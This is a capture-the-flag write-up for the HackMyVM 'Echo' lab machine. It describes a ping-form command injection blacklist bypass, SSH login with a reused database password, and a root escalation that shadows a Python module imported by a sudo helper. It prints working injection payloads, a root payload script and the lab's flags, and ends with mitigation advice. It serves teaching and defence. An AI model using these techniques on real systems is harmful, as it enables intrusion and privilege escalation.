---
layout: page
title: "Echo - HackMyVM Writeup"
subtitle: "Complete walkthrough of a ping-form command injection blacklist bypass, plaintext credential reuse, and a Python package-shadow root escalation"
permalink: /ctf/writeups/hackmyvm/echo/
platform: hackmyvm
machine_name: "Echo"
difficulty: Easy
os: Linux
---

## Machine Information

<div class="hmv-info-card">
  <div class="hmv-card-header">
    <div class="htb-header-left">
      <img src="{{ page.avatar_url | default: ('/assets/images/machines/' | append: page.machine_name | downcase | replace: ' ', '-' | replace: '_', '-' | append: '.png') | relative_url }}" alt="Echo" class="hmv-avatar-glow" onerror="this.src='{{ '/assets/images/logo.png' | relative_url }}';" />
      <div>
        <h3 class="hmv-machine-title">Echo</h3>
        <span style="font-size: 0.85rem; color: var(--text-secondary);">Linux</span>
      </div>
    </div>
    <span class="hmv-diff-badge easy">EASY</span>
  </div>

  <div class="hmv-meta-row" style="grid-template-columns: repeat(4, 1fr);">
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">Platform</span>
      <span class="hmv-meta-val orange">HackMyVM</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">OS</span>
      <span class="hmv-meta-val">Linux</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">Difficulty</span>
      <span class="hmv-meta-val">Easy</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">IP Address</span>
      <span class="hmv-meta-val" style="font-family: monospace; font-size: 0.95rem;">DHCP</span>
    </div>
  </div>
</div>

## Attack Path Overview

```mermaid
flowchart TD
    A["Recon: TCP 22 OpenSSH and 80 Apache"] --> B["robots.txt -> /backups/ and /config.php"]
    B --> C["dev_notes.txt: DB_PASS reuse and echo-report sudo hint"]
    C --> D["POST /index.php: ping target command injection"]
    D --> E["www-data RCE reads /var/www/html/config.php"]
    E --> F["SSH as clara with reused DB_PASS; read user flag"]
    F --> G["sudo NOPASSWD /usr/local/bin/echo-report"]
    G --> H["Writable /opt/echo and reporter.py in devs group"]
    H --> I["Package shadow /opt/echo/reporter/__init__.py runs as root"]
    I --> J["Read root flag; root cleanup payload removes package"]
```

> [!NOTE]
> Echo is an Easy HackMyVM Linux machine by `mikisbd`. A ping diagnostics form
> blacklists only semicolons and backticks, so alternate shell syntax yields
> command execution as `www-data`. The webroot configuration leaks a plaintext
> database password reused for SSH as `clara`, and the sudo-enabled
> `echo-report` helper imports Python from a `devs`-writable directory. No
> database password, SSH password, raw configuration file, or session value is
> reproduced in this article.

---

## Phase 1: Reconnaissance & Enumeration

### 1. Target and Services

The machine was imported as `Echo-HMV` on the `192.168.56.0/24` VirtualBox
host-only network:

| Field | Value |
|-------|-------|
| IP address | `192.168.56.111` (DHCP) |
| OS | Ubuntu 26.04.1 LTS (Resolute Raccoon) |
| Kernel | `7.0.0-31-generic` x86_64 |
| Web server | `Apache/2.4.66 (Ubuntu)` |
| SSH | `OpenSSH_10.2p1 Ubuntu 2ubuntu3.6` |
| VM | `Echo-HMV` |

A full 65,535-port TCP connect scan found only two open ports:

```text
Not shown: 65036 closed ports, 497 filtered ports
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
```

The service scan confirmed OpenSSH 10.2p1, Apache 2.4.66, the page title
**Echo Diagnostics | Network Appliance**, and two `robots.txt` disallowed paths.

### 2. Web Discovery

`http://192.168.56.111/` is a dark-themed **Echo Diagnostics Suite** page
(Firmware v1.4.2-LTS, Host `echo.hmv`). It shows a remote ICMP ping form with
`target` and `count` fields. The right-hand telemetry card names the system
administrator as Clara (`clara@echo.hmv`) and the report daemon as
`/usr/local/bin/echo-report`.

`robots.txt` returns HTTP 200 and 92 bytes:

```text
User-agent: *
Disallow: /backups/
Disallow: /config.php

# Echo Appliance Portal - echo.hmv
```

`/backups/` is an Apache directory listing (984 bytes) containing
`dev_notes.txt` (394 bytes):

```text
Internal Note - DevOps Echo Team
---------------------------------
Hi Clara,

Please remember that system administration accounts must not share credentials with web database connections in config.php.
Also, the echo-report utility in /usr/local/bin has been configured with sudo access for the 'devs' team so you can test node health summaries without requesting root password.

- DevOps Lead
```

This single note reveals the likely credential-reuse path and the privilege
escalation target. Directly requesting `/config.php` returns HTTP 200 with a
zero-length body because PHP executes the file; the source is only readable
through command execution.

---

## Phase 2: Command Injection in the Ping Form

The form posts `target` and `count` to `index.php`. The observed server-side
logic is:

```php
$target = trim($_POST['target']);
$count = isset($_POST['count']) ? intval($_POST['count']) : 2;
if ($count < 1 || $count > 4) $count = 2;

if (empty($target)) {
    $output = "[-] Error: Target host or IP address is required.";
} elseif (preg_match('/[;`]/', $target)) {
    $output = "[-] Security Warning: Semicolons and backticks are strictly filtered by the Echo Network Appliance.";
} else {
    $cmd = "ping -c " . $count . " " . $target . " 2>&1";
    $output = shell_exec($cmd);
}
```

The filter blocks only `;` and backticks. There is no argument escaping or
hostname/IP validation. The page labels its defense `Regex Level 1 (Strict)`,
but it is trivially bypassed.

### Filter Testing

| Payload | Result |
|---------|--------|
| `127.0.0.1;id` | Rejected with the fixed security warning |
| ``127.0.0.1`id` `` | Rejected with the fixed security warning |
| `127.0.0.1\|id` | `id` executed after the pipe |
| `127.0.0.1&&id` | `id` executed after a successful ping |
| `127.0.0.1` + newline + `id` | Both commands executed |
| `127.0.0.1&id` | Ping backgrounded; `id` executed |
| `$(...)` substitution | Evaluated by the shell before ping ran |

A marker request gives clean, parseable output:

```text
target=127.0.0.1&&echo __ECHO_SOLVER_MARK__&&id
count=2
```

The command output appears in the page's `<pre>` block after
`htmlspecialchars`. HTML-unescaping the block and splitting on the marker yields
the command output. The identity is:

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

Additional enumeration as `www-data` shows:

- Hostname `echo`, kernel `7.0.0-31-generic`, Ubuntu 26.04.1 LTS.
- `/var/www/html/index.php` (9,584 B), `config.php` (331 B), `robots.txt`
  (92 B), and `backups/dev_notes.txt` (394 B).
- `/usr/local/bin/echo-report` (523 B, `root:root 0755`).
- `/opt/echo` (`root:devs 0775`) containing `reporter.py` (`root:devs 0664`,
  356 B).
- Local user `clara` (UID 1001) is a member of the `devs` group (GID 1001).

---

## Phase 3: Configuration Leak, SSH, and User Flag

### 1. Leaking `config.php`

The webroot configuration is read through the command injection with base64
encoding:

```bash
base64 -w0 /var/www/html/config.php
```

Decoding the response reveals:

| Constant | Value |
|----------|-------|
| `DB_HOST` | `localhost` |
| `DB_PORT` | `3306` |
| `DB_USER` | `clara` |
| `DB_PASS` | plaintext secret, redacted |
| `DB_NAME` | `echo_diagnostics` |
| `SYSTEM_ADMIN` | `clara` |

The backup note's warning is accurate: the plaintext `DB_PASS` is reused as
Clara's SSH password. The password is intentionally not shown here or stored in
the package. The solver extracts it in memory from the decoded configuration and
passes it to `sshpass -e` through the `SSHPASS` environment variable, never on
the command line or in logs.

### 2. SSH as Clara

Using the recovered credential:

```bash
sshpass -e ssh -o StrictHostKeyChecking=no clara@192.168.56.111
```

The session confirms the account and groups:

```text
uid=1001(clara) gid=1002(clara) groups=1002(clara),1001(devs)
```

`/home/clara/user.txt` is 38 bytes including the trailing LF:

```text
HMV{HMV{7e3a91c4b2d840f6a1e582c39d04b6a8}}
```

Its SHA-256 is
`6c60c4c0f20da5270b6f5be7e950f86c40233460a9840bc919a981c626045b31`.

---

## Phase 4: Privilege Escalation to Root

### 1. Sudo Rule and Wrapper

As `clara`, `sudo -n -l` reveals:

```text
User clara may run the following commands on echo:
    (ALL : ALL) NOPASSWD: /usr/local/bin/echo-report
```

`/usr/local/bin/echo-report` is a root-owned Python wrapper:

```python
#!/usr/bin/env python3
import os
import sys

sys.path.insert(0, "/opt/echo")

try:
    import reporter
except ImportError as err:
    print(f"[-] Critical Error: Failed to import reporter module: {err}")
    sys.exit(1)

def main():
    print("==================================================")
    print("     Echo Appliance - System Diagnostics Summary  ")
    print("==================================================")
    reporter.run_report()
```

When executed through sudo, the wrapper and the imported module run as root.

### 2. Writable Import Directory

The `/opt/echo` directory is writable by the `devs` group:

```text
/opt/echo                        0775 root:devs
/opt/echo/reporter.py            0664 root:devs  356 B
/opt/echo/__pycache__            0755 root:root
/opt/echo/__pycache__/reporter.cpython-314.pyc
                                 0644 root:root  772 B
```

`reporter.py` runs basic diagnostics (`ip -brief address`, `free -h`, `uptime`)
through `subprocess`. Because `clara` belongs to `devs`, she can write in
`/opt/echo` and modify `reporter.py`.

### 3. Python Package Shadow

`echo-report` inserts `/opt/echo` at index 0 of `sys.path`. Python resolves a
package directory before a module file of the same name. Creating:

```text
/opt/echo/reporter/__init__.py
```

as `clara` shadows `/opt/echo/reporter.py`. The payload prints marker lines and
the current UID, reads `/root/root.txt`, prints an end marker, and defines a
no-op `run_report()` so the wrapper exits normally:

```python
import os
import pathlib
import sys

print("__ECHO_SHADOW_MARKER__")
print(f"__ECHO_SHADOW_UID__={os.getuid()}")
try:
    data = pathlib.Path("/root/root.txt").read_bytes()
    print("__ECHO_SHADOW_BEGIN__")
    sys.stdout.write(data.decode("utf-8", "surrogateescape"))
    if not data.endswith(b"\n"):
        sys.stdout.write("\n")
    print("__ECHO_SHADOW_END__")
except Exception as exc:
    print(f"__ECHO_SHADOW_ERR__={exc!r}")


def run_report():
    return None
```

Running the sudo helper imports the attacker package as root:

```bash
sudo -n /usr/local/bin/echo-report
```

The output includes `__ECHO_SHADOW_UID__=0`. `/root/root.txt` is 38 bytes
including the trailing LF:

```text
HMV{HMV{5c1b82e9f403d7a86b2914c03e87d19f}}
```

Its SHA-256 is
`90c57e65f8f65f7877e0502a0ca274c6aa156a2424a4bbf4794b5f6639ebe661`.

### 4. Root Cleanup

The first root execution compiles the package under
`/opt/echo/reporter/__pycache__/` as root. `clara` cannot delete that
root-owned directory, so cleanup requires a second root execution. The solver
replaces `/opt/echo/reporter/__init__.py` with a cleanup payload that calls:

```python
shutil.rmtree("/opt/echo/reporter")
```

as root, then invokes the sudo helper again. It verifies:

| Check | Result |
|-------|--------|
| `/opt/echo/reporter` | Absent |
| `reporter.py` SHA-256 | `09917637295b1ab807142fe9661d178d7e494275c3fe6263ca511134fc88edf2` (unchanged) |
| `reporter.cpython-314.pyc` SHA-256 | `d512b9a4d68f573d45bf74abd63e9cffdd8891463abfa7d0ee0216a6faac890b8` (unchanged) |
| Normal `sudo echo-report` | Completes successfully |

### 5. Alternative Root Path and Target-State Caveat

The direct overwrite path was also validated manually. Because `reporter.py` is
`0664 root:devs`, `clara` can replace it with a self-restoring root payload
after backing up the module and pyc plus owner, mode, and timestamps to
`/tmp/echo_restore`. The payload ran as UID 0 and returned the same root-flag
SHA-256; it restored the original files and metadata; post-restore hashes
matched; normal `sudo echo-report` succeeded; and the backup was removed. The
packaged solver uses the package-shadow path so `reporter.py` stays untouched.

Caveat: a legitimate baseline `sudo echo-report` run regenerated
`/opt/echo/__pycache__/reporter.cpython-314.pyc` at `2026-12-19 23:31:01 UTC`,
and creating/removing the shadow package changed the `/opt/echo` directory mtime
to `2026-12-19 23:31:56 UTC` from its original `2026-09-10 13:18:23 UTC`.
`reporter.py` mtime remained `2026-09-10 13:19:14 UTC` and both file hashes are
byte-identical. Standard authentication logs also record the SSH activity.

---

## Phase 5: Automated Exploitation

The companion package includes `tools/echo_solver.py`, an end-to-end solver that
repeats the entire chain:

1. Confirms HTTP 200 and the Echo Diagnostics title.
2. Sends a marker-based ping-form command injection request and verifies
   `www-data`.
3. Reads `/var/www/html/config.php` with base64, extracts `DB_USER` and
   `DB_PASS` in memory, and never prints the password.
4. Uses `sshpass -e` to authenticate as `clara`, verifies the sudo rule, and
   captures `/home/clara/user.txt`.
5. Verifies `/opt/echo` is clean and writable, creates the `reporter` package
   shadow, executes `sudo -n /usr/local/bin/echo-report` as UID 0, and captures
   `/root/root.txt`.
6. Replaces the package with a root cleanup payload, verifies
   `/opt/echo/reporter` is absent, and confirms `reporter.py` and pyc hashes are
   unchanged.
7. Writes exact flag files, redacted root output, cleanup evidence, and a
   sanitized `solver_validation.json`.

Example private invocation:

```bash
python3 tools/echo_solver.py 192.168.56.111 \
  --out /path/to/private/echo-run
```

`python3 -m py_compile tools/echo_solver.py` passed. The final live run started
at `2026-12-19T23:34:20Z` and completed at `2026-12-19T23:34:35Z` with exit
code 0. The solver SHA-256 is
`9f74ce1bb1e2f96f9a1c1c10952d5bf450825a8124c6bddf6360929900e49398`. Sanitized
evidence is stored in the package under `loot/`.

---

## Flags

| Tier | Flag | Raw file |
|------|------|----------|
| User | `HMV{HMV{7e3a91c4b2d840f6a1e582c39d04b6a8}}` | `/home/clara/user.txt` |
| Root | `HMV{HMV{5c1b82e9f403d7a86b2914c03e87d19f}}` | `/root/root.txt` |

Both files are 38 bytes including the trailing LF.

---

## Key Takeaways & Mitigation

1. **Never splice user input into a shell command string.** Use an argv array
   (`subprocess.run(["ping", "-c", str(count), target])`) and validate the target
   as an IP address or hostname. Blocking only `;` and backticks leaves `|`,
   `&&`, newlines, `&`, and `$()` available.
2. **Never reuse application database credentials as OS logins.** A plaintext
   `DB_PASS` in a webroot configuration file should not authenticate SSH. Use
   separate least-privileged accounts and a secret manager.
3. **Do not import privileged code from writable directories.** `/opt/echo`
   being `root:devs 0775` means every sudo run of `echo-report` can load
   attacker-controlled Python as root. Root-owned helpers must import only from
   root-owned, non-writable paths.
4. **Do not run helpers with sudo when they do not need root.** The diagnostics
   report could run as the unprivileged caller. If a privileged action is truly
   required, expose only a minimal fixed operation rather than importing an
   arbitrary module.
5. **Keep backup notes and secrets out of the webroot.** `robots.txt` advertised
   `/backups/` and `/config.php`, and the backup note pointed directly at both
   the credential reuse and the sudo helper.
6. **Verify cleanup after exploitation.** Python bytecode caches and directory
   mtimes may change even when source files are restored. Confirm directory
   absence, file hashes, ownership, modes, and normal helper behavior after the
   root exploit.
7. **Rotate leaked credentials immediately.** The database/SSH password was
   readable through remote code execution and must be treated as compromised.

---

## Sources

- [HackMyVM - Echo](https://hackmyvm.eu/machine/Echo/)
- [VulnQuest package evidence](https://github.com/vulnquest58/Writeups_Vulnquest/tree/main/HMV/Linux/Echo)
- [Python import system](https://docs.python.org/3/reference/import.html)
- [OWASP Command Injection](https://owasp.org/www-community/attacks/Command_Injection)

---

*Writeup by: vulnquest58 | Date: 20 December 2026*
